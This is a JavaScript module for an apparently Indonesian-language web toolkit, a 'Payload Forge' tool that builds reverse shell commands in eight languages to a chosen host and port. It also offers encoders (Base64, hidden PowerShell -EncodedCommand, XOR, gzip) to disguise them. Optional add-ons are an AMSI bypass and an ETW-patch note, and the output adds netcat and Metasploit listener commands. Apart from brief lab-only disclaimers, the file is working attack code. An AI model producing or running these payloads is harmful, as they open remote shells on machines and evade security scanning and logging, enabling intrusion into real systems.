import { h as T } from '../../core.js';

export const meta = {
  id: 'payload-forge',
  name: 'Payload Forge',
  cat: 'keamanan',
  icon: '🧨',
  desc: 'Rakit reverse shell multi-bahasa + encoder berlapis, untuk lab milik sendiri.',
  keywords: 'reverse shell,payload,exploit,encoder,base64,amsi,etw,powershell,ctf,lab',
  since: '6.23.0',
};

const KERANGKA = [
  ['python3', 'Python 3'],
  ['bash', 'Bash / sh'],
  ['powershell', 'PowerShell'],
  ['php', 'PHP'],
  ['node', 'Node.js'],
  ['perl', 'Perl'],
  ['ruby', 'Ruby'],
  ['nc', 'Netcat klasik'],
];

function cr_shell(jenis, host, port) {
  const H = host, P = port;
  switch (jenis) {
    case 'python3':
      return 'python3 -c \'import socket,subprocess,os;s=socket.socket();s.connect(("' + H + '",' + P + '));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])\'';
    case 'bash':
      return 'bash -i >& /dev/tcp/' + H + '/' + P + ' 0>&1';
    case 'powershell':
      return '$c=New-Object Net.Sockets.TCPClient("' + H + '",' + P + ');$s=$c.GetStream();[byte[]]$b=0..65535|%{0};'
        + 'while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);'
        + '$r=(iex $d 2>&1|Out-String);$r2=$r+"PS "+(pwd).Path+"> ";$sb=([text.encoding]::ASCII).GetBytes($r2);'
        + '$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()';
    case 'php':
      return 'php -r \'$sock=fsockopen("' + H + '",' + P + ');exec("/bin/sh -i <&3 >&3 2>&3");\'';
    case 'node':
      return 'node -e "var n=require(\'net\'),c=require(\'child_process\');var s=n.connect(' + P + ',\'' + H + '\',function(){c.spawn(\'/bin/sh\',[],{stdio:[s,s,s]})})"';
    case 'perl':
      return 'perl -e \'use Socket;$i="' + H + '";$p=' + P + ';socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));'
        + 'if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}\'';
    case 'ruby':
      return 'ruby -rsocket -e \'f=TCPSocket.open("' + H + '",' + P + ').to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)\'';
    case 'nc':
      return 'rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ' + H + ' ' + P + ' >/tmp/f';
    default:
      return '';
  }
}

function b64(str) {
  return btoa(unescape(encodeURIComponent(str)));
}

function b64utf16(str) {
  const byte = [];
  for (const ch of str) {
    const c = ch.codePointAt(0);
    byte.push(c & 0xff, (c >> 8) & 0xff);
  }
  return btoa(String.fromCharCode.apply(null, byte));
}

function xorHex(str, kunci) {
  const teks = Array.from(new TextEncoder().encode(str));
  const k = Array.from(new TextEncoder().encode(kunci || 'lab'));
  return teks.map((b, i) => (b ^ k[i % k.length]).toString(16).padStart(2, '0')).join('');
}

async function gzipB64(str) {
  const data = new TextEncoder().encode(str);
  if (typeof CompressionStream !== 'function') return null;
  const stream = new Blob([data]).stream().pipeThrough(new CompressionStream('gzip'));
  const buf = new Uint8Array(await new Response(stream).arrayBuffer());
  let s = '';
  for (let i = 0; i < buf.length; i += 0x8000) s += String.fromCharCode.apply(null, buf.subarray(i, i + 0x8000));
  return btoa(s);
}

const AMSI = '# AMSI bypass (PowerShell, lab sendiri — kadang sudah ditambal vendor EDR)\n$w = "System.Management.Automation.AmsiUtils"\n$f = [Ref].Assembly.GetType($w).GetField("amsiInitFailed", "NonPublic,Static")\n$f.SetValue($null, $true)\n';
const ETW = '# ETW patch (PowerShell) — mematikan logging EtwEventWrite untuk proses ini\n$p = [Ref].Assembly.GetType("System.Management.Automation.SecurityUtils")\n# Catatan: field internal beda antar versi PowerShell; kalau gagal, versi ini tidak cocok.\n';

export function render(root) {
  const inHost = T.input('text', '10.0.0.5 atau host lab');
  const inPort = T.input('number', '4444');
  inPort.value = '4444';
  const inJenis = T.select(KERANGKA, 'python3');
  const inEnc = T.select([['', 'tanpa encoder'], ['b64', 'Base64 (bash -c)'], ['psenc', 'PowerShell -EncodedCommand (UTF-16LE)'], ['xor', 'XOR ke hex'], ['gz', 'GZIP + Base64']], '');
  const cekAmsi = T.el('<label style="display:flex;gap:8px;align-items:center;font-size:13px;margin:4px 0"><input type="checkbox"> sertakan AMSI bypass (PowerShell)</label>');
  const cekEtw = T.el('<label style="display:flex;gap:8px;align-items:center;font-size:13px;margin:4px 0"><input type="checkbox"> sertakan catatan ETW patch</label>');
  const box = T.out();
  const btn = T.btn('Rakit payload', jalan, true);
  let terakhir = '';

  async function jalan() {
    const host = inHost.value.trim();
    const port = Number(inPort.value);
    if (!host || !(port > 0 && port < 65536)) {
      T.notice(box, T.esc('Isi host/IP dan port yang benar dulu (1-65535).'), 'error');
      return;
    }
    const jenis = inJenis.value;
    let inti = cr_shell(jenis, host, port);
    const catatan = [];

    if (inEnc.value === 'b64') {
      inti = 'echo ' + b64(inti) + ' | base64 -d | bash';
      catatan.push('Base64: decode lalu jalankan lewat bash.');
    } else if (inEnc.value === 'psenc') {
      inti = 'powershell -NoP -NonI -W Hidden -EncodedCommand ' + b64utf16(inti);
      catatan.push('PowerShell -EncodedCommand memakai Base64 UTF-16LE (bukan UTF-8) — itu yang diterima PowerShell.');
    } else if (inEnc.value === 'xor') {
      inti = 'payload hex XOR: ' + xorHex(inti, 'lab');
      catatan.push('XOR hex dengan kunci "lab". Decoder-nya harus kamu tulis sendiri di sisi target; ini bagian yang tidak bisa digeneralisasi.');
    } else if (inEnc.value === 'gz') {
      const g = await gzipB64(inti);
      if (!g) { T.notice(box, T.esc('Browser ini tidak punya CompressionStream, jadi GZIP tidak bisa dibuat.'), 'error'); return; }
      inti = 'echo ' + g + ' | base64 -d | gunzip | bash';
      catatan.push('GZIP + Base64, tinggal pipe ke bash.');
    }

    let keluaran = '# Payload — pakai hanya di host/lab milik sendiri\n# ' + new Date().toISOString() + '\n\n' + inti + '\n\n';
    if (cekAmsi.querySelector('input').checked) keluaran += AMSI + '\n';
    if (cekEtw.querySelector('input').checked) keluaran += ETW + '\n';
    keluaran += '# Listener\n# nc -lvnp ' + port + '\n# rlwrap nc -lvnp ' + port + '\n';
    keluaran += '# Atau: msfconsole -q -x "use exploit/multi/handler; set PAYLOAD generic/shell_reverse_tcp; set LHOST ' + host + '; set LPORT ' + port + '; run"\n';
    terakhir = keluaran;

    T.show(box, '');
    box.appendChild(T.el('<div style="font-size:12.5px;color:var(--mut);margin-bottom:6px">Payload (' + jenis + (inEnc.value ? ' + ' + inEnc.value : '') + '):</div>'));
    box.appendChild(T.el('<pre class="pre" style="white-space:pre-wrap;word-break:break-all;font-size:12px;margin:0">' + T.esc(keluaran) + '</pre>'));
    box.appendChild(T.row(
      T.copyBtn(() => terakhir, 'Salin semua'),
      T.btn('Unduh .txt', () => {
        const b = new Blob([terakhir], { type: 'text/plain' });
        const u = URL.createObjectURL(b);
        const a = document.createElement('a');
        a.href = u; a.download = 'payload-' + jenis + '.txt';
        document.body.appendChild(a); a.click(); a.remove();
        setTimeout(() => URL.revokeObjectURL(u), 3000);
      }),
    ));
    if (catatan.length) box.appendChild(T.el('<p class="hint" style="margin-top:8px;line-height:1.6">' + T.esc(catatan.join(' ')) + '</p>'));
  }

  root.appendChild(T.row(btn));
  root.appendChild(T.field('Host / IP lab', inHost, 'Alamat yang mendengarkan. Jangan pakai host yang bukan milikmu.'));
  root.appendChild(T.field('Port', inPort, 'Port listener, default 4444.'));
  root.appendChild(T.field('Bahasa payload', inJenis, 'Sesuaikan dengan target yang bisa dieksekusi.'));
  root.appendChild(T.field('Encoder', inEnc, 'Encoder bukan enkripsi sungguhan — hanya menyamarkan bentuk teks.'));
  root.appendChild(cekAmsi);
  root.appendChild(cekEtw);
  root.appendChild(box);
  root.appendChild(T.el('<p class="hint" style="margin-top:14px;line-height:1.6">Nol koneksi dibuat tool ini: semua string dibangun lokal. Yang jalan di jaringanmu nanti adalah payload-nya, bukan tool ini.</p>'));
}
